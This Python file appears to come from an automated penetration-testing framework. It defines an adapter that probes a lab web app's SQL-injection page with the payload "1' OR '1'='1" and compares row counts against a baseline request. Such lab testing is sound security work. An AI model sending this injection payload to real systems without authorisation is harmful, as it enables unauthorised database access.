"""Bounded SQL-injection probe adapter for lab web targets.

Claim only: compares row counts between a baseline request and one fixed
injection probe. It does not confirm the finding -- the independent
corroborator owns that, same devil's-advocate split as the vsftpd chain.
"""
from __future__ import annotations

import urllib.parse
from dataclasses import dataclass

from core.knowledge_base.models import AttackStep, Evidence

BASELINE_ID = "1"
PROBE_ID = "1' OR '1'='1"
SQLI_PATH = "vulnerabilities/sqli/"


def count_rows(html: str) -> int:
    return html.count("First name:")


@dataclass
class SqliAdapter:
    session: object
    name: str = "sqli_probe"

    def _fetch(self, user_id: str) -> str:
        query = urllib.parse.urlencode({"id": user_id, "Submit": "Submit"})
        return self.session.get(f"{SQLI_PATH}?{query}")

    def run(self, step: AttackStep) -> Evidence:
        baseline = count_rows(self._fetch(BASELINE_ID))
        probe = count_rows(self._fetch(PROBE_ID))
        return Evidence(
            "sqli_probe",
            f"baseline id={BASELINE_ID} rows={baseline}; "
            f"injection probe rows={probe}; "
            f"extra_rows={probe - baseline}",
            self.name,
        )
